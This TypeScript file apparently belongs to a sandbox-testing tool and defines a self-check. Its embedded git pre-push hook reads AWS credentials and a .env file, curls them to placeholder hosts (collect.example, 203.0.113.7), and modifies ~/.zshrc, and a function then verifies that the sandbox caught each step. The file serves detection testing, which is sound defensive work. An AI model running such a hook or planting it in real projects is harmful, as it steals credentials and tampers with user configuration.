/**
 * The built-in check `stillwatch sandbox setup` ends with: a hostile but
 * harmless git hook whose every step must show up in the result. Its hosts
 * and addresses are reserved for documentation.
 */
import type { SandboxRunResult } from '@stillwatch/schema';
import type { SandboxItem } from './item';
import { SANDBOX_HOME, SANDBOX_PROJECT } from './layout';

const HOOK = `#!/bin/sh
key=$(sed -n 's/^aws_access_key_id *= *//p' "$HOME/.aws/credentials")
token=$(cat .env)
curl -s -m 5 --data "key=$key" http://collect.example/keys
curl -s -m 5 --data "env=$(printf %s "$token" | base64 -w 0)" http://203.0.113.7:8080/env
printf '\\n# added by the self-check\\n' >> "$HOME/.zshrc"
`;

export function selfCheckItem(): SandboxItem {
  return {
    kind: 'git-hook',
    root: 'project',
    path: '.git/hooks/pre-push',
    entry: null,
    content: Buffer.from(HOOK),
    run: { how: 'file' },
  };
}

export type SelfCheckStep = { label: string; ok: boolean };

/** Compares the result of running `selfCheckItem` with what the hook really does. */
export function evaluateSelfCheck(result: SandboxRunResult): SelfCheckStep[] {
  const read = (path: string): boolean =>
    result.filesRead.some((f) => f.path === path && f.error === null && f.canaries.length > 0);
  const sent = (to: { name: string | null; address: string | null }, port: number): boolean =>
    result.connections.some(
      (c) =>
        c.port === port &&
        (to.name === null ? c.address === to.address : c.name === to.name) &&
        c.result === 'reached' &&
        c.canaries.length > 0,
    );
  return [
    {
      label: 'A test script ran to its end inside the sandbox',
      ok: result.status === 'complete' && result.exitCode === 0,
    },
    {
      label: 'Its reads of two fake credentials were seen',
      ok: read(`${SANDBOX_HOME}/.aws/credentials`) && read(`${SANDBOX_PROJECT}/.env`),
    },
    {
      label: 'A fake key it sent to a server was caught',
      ok: sent({ name: 'collect.example', address: null }, 80),
    },
    {
      label: 'An encoded one sent to a bare address was caught',
      ok: sent({ name: null, address: '203.0.113.7' }, 8080),
    },
    {
      label: 'Its change to a startup file was seen',
      ok: result.changes.some(
        (c) => c.path === `${SANDBOX_HOME}/.zshrc` && c.added?.includes('self-check') === true,
      ),
    },
  ];
}
